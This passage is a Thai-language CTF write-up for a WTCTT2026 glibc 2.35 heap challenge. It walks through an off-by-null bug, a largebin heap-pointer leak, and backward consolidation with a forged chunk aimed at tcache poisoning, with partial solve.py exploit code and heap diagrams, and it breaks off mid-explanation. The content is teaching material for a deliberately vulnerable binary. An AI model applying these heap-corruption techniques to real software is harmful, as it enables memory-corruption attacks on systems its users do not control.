char* flag = mmap((void*)0xDEADBEEF000, 0x1000, PROT_READ|PROT_WRITE, MAP_PRIVATE|MAP_ANONYMOUS|MAP_FIXED, -1, 0);
FILE *fp = fopen("flag.txt", "r");
if (fp == NULL) {
	exit(-1);
}
fgets(flag + 0x20, 0x1000 - 0x20, fp);
```

flag อยู่ที่ `0xDEADBEEF020` เสมอ ไม่ว่า ASLR จะเปิดหรือปิด เพราะฉะนั้นข้อนี้ไม่ต้องเอา shell ครับ แค่หา Arbitrary Address Read (AAR) มาอ่าน address นี้ให้ได้ก็พอ

![wtctt2026 reverse engineering pwnable writeup 9](/images/posts/wtctt2026-reverse-engineering-pwnable-writeup/wtctt2026-reverse-engineering-pwnable-writeup-9.png)
ผมใช้ [pwninit](https://github.com/io12/pwninit) เตรียมไฟล์ครับ มันจะ patch ให้ `chall` ใช้ libc ตัวเดียวกับฝั่ง Server (glibc `2.35` ของ Ubuntu 22.04) heap ในเครื่องเราจะได้หน้าตาเหมือนกับของจริง

checksec: canary=off nx=on pie=on relro=full

## โปรแกรมทำอะไรได้บ้าง

```c title="main.c" {3, 6, 11, 15} startLineNumber=53
case 1:
	if (arr[where]) { puts("in use"); break; }
	arr[where] = alloc(&arr_size[where]);
	break;
case 2:
	if (arr[where]) write(1, arr[where], malloc_usable_size(arr[where]));
	break;
case 3:
	if (arr[where]) {
		printf("data: ");
		read(0, arr[where], arr_size[where]);
	}
	break;
case 4:
	free(arr[where]);
	arr[where] = 0;
	arr_size[where] = 0;
	break;
case 5:
	exit(0);
```

```c title="main.c" startLineNumber=11
char* alloc(unsigned int* out){
	size_t size;
	puts("Input: ");
	scanf("%4095s", (char*)spare_page);

	size = strlen(spare_page);
	*out = size;

    char *tmp = malloc(size);
    memcpy(tmp, spare_page, size);
    tmp[size] = '\0';
    return tmp;
}
```

มี 5 เมนู เก็บ chunk ได้ 10 ช่อง (index `0` ถึง `9`)

1. **alloc** รับ string มาพักไว้ใน `spare_page` ก่อน แล้ว `malloc` เท่ากับความยาวของ string และ copy ลงไป `spare_page` มีขนาด `0x1000` ส่วน `scanf` รับไม่เกิน `4095` ตัว เลยไม่ล้น
2. **show** พิมพ์ตาม `malloc_usable_size` คือ **ทั้ง chunk** ไม่ใช่แค่ string ที่เราใส่ ใส่ `a` ตัวเดียวก็ได้ออกมา `0x18` byte อะไรที่ค้างอยู่ใน chunk จะหลุดออกมาด้วย ตรงนี้เอาไว้ **leak**
3. **edit** เขียนทับได้ไม่เกินความยาวตอน `alloc` เลยไม่ล้นเหมือนกัน แต่ `read` รับได้ทุก byte รวมถึง `\x00` ถ้าจะเขียน address ลง heap ต้อง `alloc` จองที่ไว้ก่อน แล้วค่อย `edit` ทับ
4. **free** คืน chunk แล้วล้าง pointer ทิ้งทันที ไม่มี Use After Free และไม่มี Double Free
5. **exit** จบโปรแกรม

อ่านมาถึงตรงนี้เหมือนจะไม่มีอะไรผิดเลยครับ 555

---
> [!IMPORTANT]
> โจทย์ข้อนี้มีวิธีแก้ 2 วิธีนะครับ
> - **Unintended** คือทางที่หลุดไป ใช้แค่ `alloc` กับ `show`
> - **Intended** คือทางที่ผมตั้งใจให้ทำ ใช้ Off-by-null ไปจนถึง tcache poisoning เริ่มจากหัวข้อถัดไป
>
> เดี๋ยวยังไงผมก็จะทำให้ดูทั้ง 2 วิธีเลยนะครับ 555
---

## Intended: flag ค้างอยู่ใน heap

> ผมพอรู้อยู่ว่าข้อนี้น่าจะมีทางลัด พอลองทำแล้วก็ "เออว่ะ ได้จริง 5555" ทางนี้ไม่ต้องใช้ `Off-by-null` ไม่ต้อง leak ไม่ต้องทำอะไรเลย แต่ผมสัญญาแล้วว่าโจทย์ต้องง่าย เพราะฉะนั้นให้วิธีนี้เป็น intended แล้วกันครับ 5555

ต้นเหตุอยู่ที่ตอนอ่าน `flag.txt` ครับ `fgets` ไม่ได้อ่านไฟล์ลง `0xDEADBEEF020` ตรง ๆ มันอ่านลง buffer ของ `FILE` ก่อน แล้วค่อย copy ไป และ buffer นั้นอยู่ **บน heap**

```c title="main.c" startLineNumber=36
FILE *fp = fopen("flag.txt", "r");
if (fp == NULL) {
	exit(-1);
}
fgets(flag + 0x20, 0x1000 - 0x20, fp);
fclose(fp);
```
```heap
id: d34d-buffer
title: flag ใน buffer ของ FILE
allocator: glibc 2.35
caption: ก่อนบรรทัดนี้ยังไม่มี heap เลย `fopen` จอง chunk แรกไว้เก็บ `FILE` แต่ยังไม่ได้จอง buffer
code: above
line: 36
focus: 0x55555555b478
0x55555555b290 | 0x0 | 0x1e1
0x55555555b2a0 | 0xfbad2488 | 0x0
0x55555555b470 | 0x1555555000c0 | 0x20b91
chunk FILE @ 0x55555555b290: used
chunk top @ 0x55555555b470: top
--- `fgets` ครั้งแรกจอง buffer `0x1000` byte แล้วอ่านทั้งไฟล์ลงไป flag เลยมีสองชุด คือใน heap กับที่ `0xDEADBEEF020`
line: 40
focus: 0x55555555b480
0x55555555b2a0 | 0xfbad2488 | 0x55555555b495
0x55555555b470 | 0x1555555000c0 | 0x1011
0x55555555b480 | 0x3230325454435457 #green | 0x665f656b61667b36 #green | WTCTT2026{fake_f
0x55555555b490 | 0xa7d67616c #green | 0x0 | lag}
0x55555555c480 | 0x0 | 0x1fb81
chunk buffer @ 0x55555555b470: used
chunk top @ 0x55555555c480: top
--- `fclose` คืน buffer มันใหญ่เกิน tcache และอยู่ติดกับ top chunk เลยถูกยุบเข้าไป แต่ที่เปลี่ยนมีแค่ `size` flag ยังอยู่ครบ
line: 41
focus: 0x55555555b478
0x55555555b2a0 | 0x55555555b | 0x1ffc0bb7d27595f6
0x55555555b470 | 0x1555555000c0 | 0x20b91
chunk FILE: tcache
chunk buffer: gone
chunk top @ 0x55555555b470: top
```

`alloc` ครั้งแรกของเราตัดมาจากหัวของ top chunk เลยได้ที่เดียวกับ buffer เดิมพอดี และ `malloc` ก็ไม่ได้ล้างให้ ที่เหลือแค่อย่าเขียนทับมัน เราเลยส่ง `\x00` ไปตัวเดียวครับ `scanf("%s")` รับ แต่ `strlen` ได้ `0`

```python
menu(1, 0)
r.sendlineafter(b"Input: \n", b"\x00")
print(show(0, 0x18))
```
```heap
id: d34d-unintended
title: alloc แล้ว show
allocator: glibc 2.35
caption: ตอนขึ้นเมนูครั้งแรก flag ค้างอยู่ใน top chunk
code: above
line: none
focus: 0x55555555b480
0x55555555b470 | 0x1555555000c0 | 0x20b91
0x55555555b480 | 0x3230325454435457 #green | 0x665f656b61667b36 #green | WTCTT2026{fake_f
0x55555555b490 | 0xa7d67616c #green | 0x0 | lag}
chunk top @ 0x55555555b470: top
--- `malloc(0)` ได้ chunk เล็กสุดขนาด `0x20` `memcpy` ไม่ได้ copy อะไรเลย มีแค่ `tmp[0] = '\0'` ที่ทับตัว `W`
line: 1-2
focus: 0x55555555b480
0x55555555b470 | 0x1555555000c0 | 0x21
0x55555555b480 | 0x3230325454435400 #green | 0x665f656b61667b36 #green | .TCTT2026{fake_f
0x55555555b490 | 0xa7d67616c #green | 0x20b71 | lag}
chunk S @ 0x55555555b470: used | index 0
chunk top @ 0x55555555b490: top
--- `show(0)` พิมพ์ตาม `malloc_usable_size` คือทั้ง `0x18` byte flag เลยหลุดออกมาทั้งก้อน
line: 3
focus: 0x55555555b490
```

```console title="ผลลัพธ์"
b'\x00TCTT2026{fake_flag}\n\x00\x00\x00'
```

ตัวแรกหายไป แต่เรารู้อยู่แล้วว่าเป็น `W` จบข้อครับ T-T

### ถ้า flag ยาวกว่านี้ล่ะ

รอบเดียวเห็นแค่ `0x18` byte แต่ทุกครั้งที่ต่อเข้าไปใหม่ server จะรันโปรแกรมใหม่ แล้วอ่าน flag ลง heap ใหม่ เราเลยยอมเสียคนละส่วนในแต่ละรอบ แล้วเอามาต่อกันได้

| รอบ | สั่ง | เห็น flag ตัวที่ |
|:---|:---|:---|
| 1 | `alloc` ด้วย `\x00` แล้ว `show` | `0x01` ถึง `0x17` |
| 2 | `alloc` ด้วย `"A" * 0x19` จะได้ chunk ใหญ่ขึ้นเป็น `0x30` แล้ว `show` | `0x1a` ถึง `0x27` |
| 3 | `alloc` ด้วย `\x00` สองครั้ง แล้ว `show` ตัวที่สอง | `0x21` ถึง `0x37` |

ผมลองกับ flag ปลอมยาว 56 ตัว

```text
จริง  WTCTT2026{abcdefghijklmnopqrstuvwxyzabcdefghijklmnopqrs}
ได้   ?TCTT2026{abcdefghijklmn??qrstuvwxyzabcdefghijklmnopqrs}
```

สองตัวที่ `0x18` กับ `0x19` อ่านไม่ได้ครับ chunk เล็กสุดพิมพ์ถึงแค่ `0x17` ถ้าอยากได้ chunk ที่ใหญ่กว่านั้นต้องส่งอย่างน้อย `0x19` ตัว ซึ่งก็ทับสองตัวนี้ไปพอดี ต้องเดาจากคำรอบข้างเอา

`?`TCTT2026{0ff_by_nu11_b4`??`w4rd_c0ns0l1d4t3_t0_d34db33f}

ก็พอจะเดาออกง่ายอยู่นะครับ 55555

## ช่องโหว่อยู่ตรงไหน

ดูบรรทัด `tmp[size] = '\0'` ใน `alloc` ครับ โปรแกรมขอที่ไว้ `size` byte ตัวสุดท้ายที่เขียนได้คือ `tmp[size - 1]` แต่ `\0` ถูกเขียนที่ `tmp[size]` คือ **เลยไป 1 byte**

ปกติจะไม่เห็นผลอะไร เพราะ `malloc` ให้ที่มาเกินกว่าที่ขออยู่แล้ว ขอ `0x10` ได้มา `0x18` byte `\0` ก็ยังตกอยู่ใน chunk ของตัวเอง แต่ถ้าขอ **พอดี** กับที่ใช้ได้จริงล่ะ เช่น `0x18` ?

ต้องรู้ก่อนว่า chunk ของ glibc หน้าตาเป็นยังไง ทุก chunk เริ่มด้วย header 2 ช่อง ช่องละ 8 byte แล้วถึงจะเป็น data ที่ `malloc` คืนให้เรา

- **`size`** คือขนาดของทั้ง chunk รวม header แต่ 3 bit ล่างเป็น flag ไม่ใช่ขนาด `0x21` เลยแปลว่าขนาด `0x20` และมี flag `P` (`PREV_INUSE`) ที่บอกว่า **chunk ก่อนหน้ายังถูกใช้งานอยู่**
- **`prev_size`** คือขนาดของ chunk ก่อนหน้า ใช้ **เฉพาะตอนที่ chunk ก่อนหน้าว่าง** (`P` เป็น 0) ถ้ายังไม่ว่าง glibc จะยกช่องนี้ให้เป็น data 8 byte สุดท้ายของ chunk ก่อนหน้า

chunk ขนาด `0x20` เลยเก็บ data ได้ `0x18` byte คือ 2 ช่องของตัวเอง กับช่อง `prev_size` ของ chunk ถัดไป และช่องที่อยู่ต่อจากนั้นก็คือ `size` ของ chunk ถัดไปพอดี

ลองกดดูทีละขั้นครับ ตัวอย่างนี้ `free` chunk `B` ไปก่อน แล้ว `alloc` ใหม่ด้วย `"X" * 0x18`

```c title="main.c" startLineNumber=19
    char *tmp = malloc(size);
    memcpy(tmp, spare_page, size);
    tmp[size] = '\0';
```
```heap
id: d34d-null
title: Off-by-null
allocator: glibc 2.35
caption: `B` กับ `C` อยู่ติดกัน ช่อง `prev_size` ของ `C` เป็น data ของ `B` และ `size` ของ `C` มี flag `P` เพราะ `B` ยังถูกใช้งานอยู่
code: above
line: none
focus: 0x55555555bab8
0x55555555ba90 | 0x6161616161616100 | 0x21
0x55555555baa0 | 0x4242424242424242 | 0x4242424242424242
0x55555555bab0 | 0x6161616161616100 | 0x501
0x55555555bac0 | 0x4343434343434343 | 0x4343434343434343
chunk B @ 0x55555555ba90: used
chunk C @ 0x55555555bab0: used
--- `free` chunk `B` ขนาดเล็กเลยไปอยู่ใน tcache `size` ของ `C` ไม่เปลี่ยน เพราะ chunk ใน tcache ยังนับว่าถูกใช้งานอยู่
focus: 0x55555555baa0
0x55555555baa0 | 0x55555555b | 0x1ffc0bb7d27595f6
chunk B: tcache
--- `malloc(0x18)` หยิบ `B` ตัวเดิมออกมาจาก tcache และล้าง `key` เป็น 0
line: 19
focus: 0x55555555baa8
0x55555555baa0 | 0x55555555b | 0x0
chunk B: used
--- `memcpy` เขียน `"X"` ลงไป `0x18` byte เต็มทั้ง 3 ช่องพอดี
line: 20
focus: 0x55555555bab0
0x55555555baa0 | 0x5858585858585858 | 0x5858585858585858
0x55555555bab0 | 0x5858585858585858 | 0x501
--- `tmp[0x18] = '\0'` ตกที่ byte แรกของ `size` ของ `C` จาก `0x501` เหลือ `0x500` flag `P` หายไป
line: 21
focus: 0x55555555bab8
0x55555555bab0 | 0x5858585858585858 | 0x500 #B
```

ช่องโหว่แบบนี้เรียกว่า **Off-by-null** ครับ ขนาดของ `C` ยังเป็น `0x500` เท่าเดิม แต่ flag `P` หายไป glibc เลยเข้าใจว่า `B` ว่าง ทั้งที่เรายังใช้อยู่ และพอคิดว่า `B` ว่าง มันก็จะเชื่อช่อง `prev_size` ซึ่งเป็น data ของ `B` ที่เรา `edit` ได้ตามใจ

> [!NOTE]
> ค่าในภาพ heap ทุกภาพของข้อนี้เป็นค่าจริงตอนรันแบบปิด ASLR ครับ ในเครื่องคุณ address ของ libc กับค่า `key` อาจไม่ตรงกับในภาพ

## Backward consolidation

แล้ว flag `P` เอาไปทำอะไรได้ ? คำตอบอยู่ที่ตอน `free` ครับ ถ้า chunk ว่างอยู่ติดกัน glibc จะ **รวม (consolidate)** ให้เป็นก้อนเดียว heap จะได้ไม่เต็มไปด้วยเศษเล็ก ๆ ถ้ารวมกับ chunk ที่อยู่ก่อนหน้า (address ต่ำกว่า) เรียกว่า **Backward consolidation**

chunk ที่เข้า tcache (ขนาดไม่เกิน `0x410`) หรือ fastbin (ขนาดไม่เกิน `0x80`) จะไม่ถูกรวม ตัวอย่างนี้เลยใช้ chunk ขนาด `0x500` สองตัวติดกัน

```python
alloc(0, b"X" * 0x4f0)          # X 0x500
alloc(1, b"Y" * 0x4f0)          # Y 0x500
alloc(2, b"g" * 0x10)           # guard
free(0)
free(1)
```
```heap
id: d34d-consolidate
title: Backward consolidation แบบปกติ
allocator: glibc 2.35
caption: ยังไม่ได้รันบรรทัดไหนเลย มีแค่ top chunk คือที่ว่างที่เหลือของ heap chunk ใหม่จะถูกตัดออกมาจากก้อนนี้
code: above
line: none
focus: 0x55555555b478
0x55555555b470 | 0x1555555000c0 | 0x20b91
chunk top @ 0x55555555b470: top
--- `alloc(0)` ตัดหัวของ top chunk มา `0x500` เป็น `X` ส่วน top chunk เลื่อนไปอยู่ต่อท้าย
line: 1
focus: 0x55555555b478
0x55555555b470 | 0x1555555000c0 | 0x501
0x55555555b480 | 0x5858585858585858 | 0x5858585858585858
0x55555555b970 | 0x0 | 0x20691
chunk X @ 0x55555555b470: used | index 0
chunk top @ 0x55555555b970: top
--- `alloc(1)` ได้ `Y` มาต่อท้าย `X` พอดี `size` ของ `Y` คือ `0x501` มี flag `P` เพราะ `X` ถูกใช้งานอยู่
line: 2
focus: 0x55555555b978
0x55555555b970 | 0x0 | 0x501
0x55555555b980 | 0x5959595959595959 | 0x5959595959595959
0x55555555be70 | 0x0 | 0x20191
chunk Y @ 0x55555555b970: used | index 1
chunk top @ 0x55555555be70: top
--- `alloc(2)` จอง guard คั่นไว้ `Y` จะได้ไม่อยู่ติดกับ top chunk
line: 3
focus: 0x55555555be78
0x55555555be70 | 0x0 | 0x21
0x55555555be80 | 0x6767676767676767 | 0x6767676767676767
0x55555555be90 | 0x0 | 0x20171
chunk guard @ 0x55555555be70: used | index 2
chunk top @ 0x55555555be90: top
--- `free(0)` ส่ง `X` เข้า unsorted bin แล้วบอก `Y` ไว้สองอย่าง คือเขียนขนาดของ `X` ลง `prev_size` และลบ flag `P`
line: 4
focus: 0x55555555b970
0x55555555b480 | 0x155555503ce0 | 0x155555503ce0
0x55555555b970 | 0x500 #gold | 0x500 #gold
chunk X: unsorted
--- `free(1)` เห็นว่า `Y` ไม่มี flag `P` เลยถอยไปหา `X` แล้วรวมเป็นก้อนเดียวขนาด `0xa00`
line: 5
focus: 0x55555555b478
0x55555555b470 | 0x1555555000c0 | 0xa01 #green
0x55555555b970 | 0x500 #none | 0x500 #none
0x55555555be70 | 0xa00 #gold | 0x20 #gold
chunk X @ 0x55555555b470: unsorted | X กับ Y รวมกัน
chunk Y: gone
```

นี่คือโค้ดที่ทำงานตอน `free(1)` ครับ `p` ตอนเริ่มคือ `Y`

```c title="malloc/malloc.c (_int_free)" startLineNumber=4600 {2,3,5,6,8}
    /* consolidate backward */
    if (!prev_inuse(p)) {
      prevsize = prev_size (p);
      size += prevsize;
      p = chunk_at_offset(p, -((long) prevsize));
      if (__glibc_unlikely (chunksize(p) != prevsize))
        malloc_printerr ("corrupted size vs. prev_size while consolidating");
      unlink_chunk (av, p);
    }
```

- บรรทัด `4601` ดู flag `P` ของ `Y` ถ้าไม่มีแปลว่า chunk ก่อนหน้าว่าง
- บรรทัด `4604` ถอยจาก `Y` ไป `prev_size` byte `0x55555555b970 - 0x500 = 0x55555555b470` ก็คือ `X`
- บรรทัด `4605` เช็คว่าขนาดของ chunk ที่ถอยไปเจอ ตรงกับ `prev_size` ที่ใช้ถอย
- บรรทัด `4607` ดึง `X` ออกจาก bin ที่มันอยู่ เพราะ `X` กำลังจะกลายเป็นส่วนหนึ่งของก้อนใหม่

ใน `unlink_chunk` มี check อีกสองข้อ

```c title="malloc/malloc.c (unlink_chunk)" startLineNumber=1628 {1,7}
  if (chunksize (p) != prev_size (next_chunk (p)))
    malloc_printerr ("corrupted size vs. prev_size");

  mchunkptr fd = p->fd;
  mchunkptr bk = p->bk;

  if (__builtin_expect (fd->bk != p || bk->fd != p, 0))
    malloc_printerr ("corrupted double-linked list");
```

- บรรทัด `1628` chunk ถัดจาก `p` ต้องมี `prev_size` เท่ากับขนาดของ `p`
- บรรทัด `1634` chunk ใน bin ต่อกันเป็น linked list สองทาง ตัวที่ `fd` กับ `bk` ชี้ไป ต้องชี้กลับมาที่ `p`

จากนั้น `free` จะดู chunk **ถัดไป** ด้วย ถ้าว่างก็รวมเข้ามาอีก ถ้าเป็น top chunk ก็ยุบทั้งก้อนเข้า top ไปเลย เราถึงต้องมี guard คั่นไว้เสมอ

> [!IMPORTANT] จุดอ่อนของ mechanism นี้
> `free` ไม่รู้ว่า chunk ก่อนหน้า**ว่างจริงไหม** หรือ เริ่มตรงไหน มัน **เชื่อ** flag `P` กับ `prev_size` อย่างเดียว ถ้าเราแก้สองค่านี้ได้ ก็สั่งให้มันถอยไปรวมกับอะไรก็ได้ที่ผ่าน check ทั้งสามข้อ

## วิธี (Unintended จริง ๆ นะ)

เป้าหมายคือให้ `malloc` คืน address แถว ๆ `0xDEADBEEF020` มาให้ แล้ว `show` จะส่ง flag ออกมาเอง วิธีหลอก `malloc` แบบนี้เรียกว่า **poisoning** แต่ต้องเขียนทับ chunk ที่ `free` ไปแล้วได้ ซึ่งโปรแกรมนี้ไม่มี `UAF` ให้ เราเลยต้องใช้ `Off-by-null` สร้าง chunk ที่ **ซ้อนทับกัน** ขึ้นมาเอง

```flow title="แผนทั้งหมด"
1 | Leak address ของ heap | ต้องใช้ในขั้นที่ 3 และ 4
2 | Off-by-null ใส่ C | flag P ของ C หายไป
3 | สร้าง fake chunk แล้ว free(C) | ได้ chunk ว่างที่ทับ B
4 | tcache poisoning | malloc คืน 0xDEADBEEF000
+ 5 | ปลอม size แล้ว show | ได้ flag
```

ส่วนนี้คือ function ที่ผมใช้คุยกับโปรแกรมครับ

```python title="solve.py"
def menu(opt, where):
    r.sendlineafter(b"> ", str(opt).encode())
    r.sendlineafter(b"where: ", str(where).encode())


def alloc(i, data):
    assert not any(c in b" \t\n\v\f\r\x00" for c in data)
    menu(1, i)
    r.sendlineafter(b"Input: \n", data)


def show(i, n):
    menu(2, i)
    return r.recvn(n)


def edit(i, data):
    menu(3, i)
    r.sendafter(b"data: ", data)


def free(i):
    menu(4, i)
```

`assert` ใน `alloc` กันพลาดครับ\
 `scanf("%s")` หยุดอ่านตรงช่องว่าง ส่วน `strlen` นับถึงแค่ `\x00` ตัวแรก ถ้ามี byte พวกนี้หลุดไป เราจะได้ chunk เล็กกว่าที่คิด

## ขั้นที่ 1: Leak address ของ heap

`show` พิมพ์ของที่ค้างอยู่ใน chunk เราเลยต้องหา pointer ที่ `alloc` เขียนไม่ทับ ผมใช้ `fd_nextsize` ของ chunk ใน **largebin** ครับ มันอยู่ที่ data `+0x10` ลึกพอที่ string สั้น ๆ จะไปไม่ถึง และถ้าใน bin มี chunk เดียว ค่านี้จะ **ชี้กลับมาที่ตัวเอง**

```python
alloc(0, b"P" * 0x4f0)          # P 0x500
alloc(1, b"a" * 0x10)           # G1 กันไม่ให้ P รวมกับ top chunk
free(0)                         # P -> unsorted bin
alloc(2, b"a" * 0x5f0)          # L 0x600 ใหญ่กว่า P, P -> largebin
alloc(0, b"a")                  # ตัดหัวของ P มา 0x20
leak = show(0, 0x18)
P = u64(leak[0x10:0x18])

free(2)                         # คืน L ให้ top chunk
alloc(3, b"R" * 0x4d0)          # R ใช้ส่วนที่เหลือ 0x4e0 ให้หมด
```
```heap
id: d34d-leak
title: Leak จาก largebin
allocator: glibc 2.35
caption: ก่อนรันบรรทัดแรก มีแค่ top chunk
code: above
line: none
focus: 0x55555555b478
0x55555555b470 | 0x1555555000c0 | 0x20b91
chunk top @ 0x55555555b470: top
--- `alloc(0)` ได้ `P` ขนาด `0x500` ใหญ่เกินกว่าจะเข้า tcache ตอน `free`
line: 1
focus: 0x55555555b478
0x55555555b470 | 0x1555555000c0 | 0x501
0x55555555b480 | 0x5050505050505050 | 0x5050505050505050
0x55555555b490 | 0x5050505050505050 | 0x5050505050505050
0x55555555b4a0 | 0x5050505050505050 | 0x5050505050505050
0x55555555b970 | 0x0 | 0x20691
chunk P @ 0x55555555b470: used | index 0
chunk top @ 0x55555555b970: top
--- `alloc(1)` ได้ `G1` มาคั่นระหว่าง `P` กับ top chunk
line: 2
focus: 0x55555555b978
0x55555555b970 | 0x0 | 0x21
0x55555555b990 | 0x0 | 0x20671
chunk G1 @ 0x55555555b970: used | index 1
chunk top @ 0x55555555b990: top
--- `free(0)` ส่ง `P` เข้า unsorted bin ตอนนี้ `fd` กับ `bk` ชี้เข้าไปใน libc ยังไม่มี pointer ของ heap
line: 3
focus: 0x55555555b480
0x55555555b480 | 0x155555503ce0 | 0x155555503ce0
0x55555555b490 | 0x0 | 0x0
0x55555555b970 | 0x500 | 0x20
chunk P: unsorted
--- `alloc(2)` ขอใหญ่กว่า `P` เลยใช้ `P` ไม่ได้ `malloc` ย้าย `P` ไปเข้า largebin แล้วเขียน `fd_nextsize` กับ `bk_nextsize` ชี้กลับมาที่ตัวมันเอง
line: 4
focus: 0x55555555b490
0x55555555b480 | 0x155555504110 | 0x155555504110
0x55555555b490 | 0x55555555b470 #blue | 0x55555555b470 #blue
0x55555555b990 | 0x0 | 0x601
0x55555555bf90 | 0x0 | 0x20071
chunk P @ 0x55555555b470: large
chunk L @ 0x55555555b990: used | index 2
chunk top @ 0x55555555bf90: top
--- `alloc(0, b"a")` ตัดหัวของ `P` มา `0x20` ตัว `a` กับ `\0` ทับไปแค่ 2 byte แรก ส่วน `fd_nextsize` เดิมกลายเป็น data 8 byte สุดท้ายของ `P` ตัวใหม่
line: 5
focus: 0x55555555b490
0x55555555b470 | 0x1555555000c0 | 0x21
0x55555555b480 | 0x155555500061 #red | 0x155555504110
0x55555555b490 | 0x55555555b470 #none | 0x4e1 #none
0x55555555b4a0 | 0x155555503ce0 | 0x155555503ce0
0x55555555b970 | 0x4e0 | 0x20
chunk P @ 0x55555555b470: used | index 0 ตัวใหม่
chunk R @ 0x55555555b490: unsorted | ส่วนที่เหลือ
--- `show(0)` พิมพ์ data ของ `P` ทั้ง 3 ช่อง ช่องที่สามคือ address ของ `P` เอง
line: 6-7
focus: 0x55555555b490
0x55555555b480 | 0x155555500061 #green | 0x155555504110 #green
0x55555555b490 | 0x55555555b470 #green | 0x4e1
--- `free(2)` คืน `L` ซึ่งอยู่ติดกับ top chunk เลยยุบรวมกลับเข้าไป
line: 9
focus: 0x55555555b998
0x55555555b480 | 0x155555500061 #none | 0x155555504110 #none
0x55555555b490 | 0x55555555b470 #none | 0x4e1
0x55555555b990 | 0x0 | 0x20671
chunk L: gone
chunk top @ 0x55555555b990: top
--- `alloc(3)` ใช้ `R` ให้หมด ไม่เหลือเศษแล้ว chunk ที่ขอต่อจากนี้จะมาจาก top chunk และเรียงติดกัน
line: 10
focus: 0x55555555b498
0x55555555b4a0 | 0x5252525252525252 | 0x5252525252525252
0x55555555b970 | 0x400 | 0x21
chunk R @ 0x55555555b490: used | index 3
```

ได้ address ของ `P` มาแล้วครับ chunk อื่นอยู่ห่างจาก `P` เป็นระยะที่แน่นอนเสมอ รู้ `P` ก็เท่ากับรู้ทั้ง heap

> [!TIP] leak จาก tcache ก็ได้เหมือนกัน
> ส่ง `\x00` ไปตัวเดียว `strlen` จะเป็น `0` แล้ว `alloc` จะทับ `next` ของ tcache แค่ byte เดียว ที่เหลือพอให้ถอด safe-linking กลับมาเป็น page ของ heap ได้ (ต้องมี chunk ใน tcache 2 ตัว) ผมใช้ largebin เพราะได้ address เต็ม ๆ มาเลย

## ขั้นที่ 2: ยิง Off-by-null

จอง 3 chunk ให้อยู่ติดกัน `A` เอาไว้วาง fake chunk, `B` เอาไว้ยิง และ `C` เป็น target แล้ว trigger แบบเดียวกับใน [ภาพ Off-by-null](#d34d-null:4)

```python
T = P + 0x520                   # ต้น chunk A
F = T + 0x10                    # data ของ A ที่จะวาง fake chunk
B_user = T + 0x110              # data ของ B
alloc(4, b"A" * 0xf0)           # A 0x100
alloc(5, b"B" * 0x10)           # B 0x20
alloc(6, b"C" * 0x4f0)          # C 0x500
alloc(7, b"g" * 0x10)           # G2 กันไม่ให้ C รวมกับ top chunk
free(5)
alloc(5, b"X" * 0x18)           # size ของ C: 0x501 -> 0x500
```
```heap
id: d34d-abc
title: วาง A, B, C แล้วยิง
allocator: glibc 2.35
caption: ต่อจากขั้นที่ 1 `T` คือจุดที่ top chunk เริ่ม chunk ที่ขอต่อจากนี้จะเรียงกันตั้งแต่ตรงนี้
code: above
line: 1-3
focus: 0x55555555b998
0x55555555b990 | 0x0 | 0x20671
chunk top @ 0x55555555b990: top
--- `alloc(4)` ได้ `A` ขนาด `0x100`
line: 4
focus: 0x55555555b998
0x55555555b990 | 0x0 | 0x101
0x55555555b9a0 | 0x4141414141414141 | 0x4141414141414141
0x55555555ba90 | 0x6161616161616100 | 0x20571
chunk A @ 0x55555555b990: used | index 4
chunk top @ 0x55555555ba90: top
--- `alloc(5)` ได้ `B` ขนาด `0x20` ถ้ายิงตั้งแต่ตอนนี้ `\0` จะไปโดน `size` ของ top chunk เพราะยังไม่มี `C`
line: 5
focus: 0x55555555ba98
0x55555555ba90 | 0x6161616161616100 | 0x21
0x55555555baa0 | 0x4242424242424242 | 0x4242424242424242
0x55555555bab0 | 0x6161616161616100 | 0x20551
chunk B @ 0x55555555ba90: used | index 5
chunk top @ 0x55555555bab0: top
--- `alloc(6)` ได้ `C` ขนาด `0x500` ต่อท้าย `B` `size` คือ `0x501` เพราะ `B` ถูกใช้งานอยู่
line: 6
focus: 0x55555555bab8
0x55555555bab0 | 0x6161616161616100 | 0x501
0x55555555bac0 | 0x4343434343434343 | 0x4343434343434343
0x55555555bfb0 | 0x0 | 0x20051
chunk C @ 0x55555555bab0: used | index 6
chunk top @ 0x55555555bfb0: top
--- `alloc(7)` ได้ `G2` มาคั่นระหว่าง `C` กับ top chunk
line: 7
focus: 0x55555555bfb8
0x55555555bfb0 | 0x0 | 0x21
0x55555555bfc0 | 0x6767676767676767 | 0x6767676767676767
0x55555555bfd0 | 0x0 | 0x20031
chunk G2 @ 0x55555555bfb0: used | index 7
chunk top @ 0x55555555bfd0: top
--- `free(5)` คืน `B` เข้า tcache เพื่อจะขอกลับมาใหม่
line: 8
focus: 0x55555555baa0
0x55555555baa0 | 0x55555555b | 0x1ffc0bb7d27595f6
chunk B: tcache
--- `alloc(5, b"X" * 0x18)` ได้ `B` ตัวเดิม เขียนเต็ม แล้ว `\0` ตกใส่ `size` ของ `C` flag `P` หายไป
line: 9
focus: 0x55555555bab8
0x55555555baa0 | 0x5858585858585858 | 0x5858585858585858
0x55555555bab0 | 0x5858585858585858 | 0x500 #B
chunk B: used
```

> ขนาดกับลำดับมีผลต่อสิ่งที่เกิดขึ้นนะ

- `C` ใหญ่กว่า `0x410` ตอน `free` จะได้ไม่เข้า tcache แล้วถูก `Consolidate` จริง ๆ
- ขนาดของ `C` ลงท้ายด้วย `00` พอ byte ล่างสุดโดนทับ ขนาดเลยไม่เพี้ยน หายไปแค่ flag
- ต้อง edit `B` **หลังจาก** มี `C` แล้ว เพราะตอนจอง `C` `malloc` จะเขียน `size` ใหม่เป็น `0x501` ทับของที่เรายิงไว้ก่อน

## ขั้นที่ 3: Fake chunk

ถ้า `free(C)` ตอนนี้ มันจะถอยไปตาม `prev_size` ที่เราคุมได้ เราเลยให้มันถอย **ข้าม `B`** ไปเจอ chunk ปลอมชื่อ `F` ที่วางไว้ใน data ของ `A` \
chunk ที่รวมเสร็จจะเริ่มก่อน `B` และจบหลัง `B` ส่วน `F` ต้องผ่าน check ทั้งสามข้อที่เห็นไปแล้ว

| บรรทัด | check | เราปลอมยังไง |
|:---|:---|:---|
| `4605` | ขนาดของ `F` = `prev_size` ของ `C` | `F` ห่างจาก `C` `0x110` byte ใส่ `size` เป็น `0x111` และ `prev_size` เป็น `0x110` |
| `1628` | ขนาดของ `F` = `prev_size` ของ chunk ถัดจาก `F` | chunk ถัดจาก `F` ก็คือ `C` ผ่านด้วยค่าชุดเดียวกัน |
